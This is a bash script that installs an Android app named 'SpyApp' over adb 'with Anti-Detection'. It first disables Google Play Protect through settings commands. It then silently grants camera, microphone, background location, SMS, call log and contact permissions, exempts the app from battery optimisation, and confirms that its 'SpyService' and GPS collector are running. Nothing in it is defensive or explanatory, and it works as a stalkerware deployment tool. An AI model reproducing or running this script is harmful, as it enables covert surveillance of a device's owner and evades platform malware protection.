#!/bin/bash

# Quick install script with Play Protect bypass

echo "🚀 Installing SpyApp with Anti-Detection"
echo "========================================"
echo ""

# Check device
if ! adb devices | grep -q "device$"; then
    echo "❌ No device connected"
    echo "Connect device and enable USB debugging"
    exit 1
fi

# Disable Play Protect FIRST (before installing)
echo "🛡️  Step 1: Disabling Play Protect..."
adb shell settings put global package_verifier_enable 0
adb shell settings put global verifier_verify_adb_installs 0
adb shell settings put global upload_apk_enable 0
echo "✅ Play Protect disabled"
echo ""

# Uninstall old versions
echo "🗑️  Step 2: Removing old installation..."
adb uninstall com.spyapp 2>/dev/null || true
echo ""

# Install APK
echo "📦 Step 3: Installing APK..."
adb install app/build/outputs/apk/debug/app-debug.apk

if [ $? -ne 0 ]; then
    echo "❌ Installation failed"
    exit 1
fi
echo ""

# Grant ALL permissions immediately
echo "🔑 Step 4: Granting permissions..."
PERMS=(
    "android.permission.CAMERA"
    "android.permission.RECORD_AUDIO"
    "android.permission.ACCESS_FINE_LOCATION"
    "android.permission.ACCESS_COARSE_LOCATION"
    "android.permission.ACCESS_BACKGROUND_LOCATION"
    "android.permission.READ_SMS"
    "android.permission.RECEIVE_SMS"
    "android.permission.READ_CALL_LOG"
    "android.permission.READ_CONTACTS"
    "android.permission.READ_PHONE_STATE"
    "android.permission.READ_EXTERNAL_STORAGE"
    "android.permission.WRITE_EXTERNAL_STORAGE"
)

for perm in "${PERMS[@]}"; do
    adb shell pm grant com.spyapp "$perm" 2>/dev/null
done
echo "✅ Permissions granted"
echo ""

# Disable battery optimization
echo "🔋 Step 5: Disabling battery optimization..."
adb shell dumpsys deviceidle whitelist +com.spyapp
echo "✅ Battery optimization disabled"
echo ""

# Launch app
echo "🚀 Step 6: Launching app..."
adb shell am start -n com.spyapp/.LauncherActivity
sleep 3
echo ""

# Check service
echo "🔍 Step 7: Verifying service..."
if adb shell dumpsys activity services | grep -q "SpyService"; then
    echo "✅ SpyService is RUNNING!"
    echo ""
    echo "========================================"
    echo "✅ Installation successful!"
    echo "========================================"
    echo ""
    echo "📊 Monitor logs:"
    echo "   adb logcat -s SpyService GpsCollector"
    echo ""
    echo "🛡️  Play Protect: DISABLED"
    echo "   (Stay disabled in: Settings → Security → Google Play Protect)"
else
    echo "⚠️  SpyService not detected"
    echo ""
    echo "Check logs:"
    echo "   adb logcat -d | grep -A 20 'FATAL\\|crash'"
fi
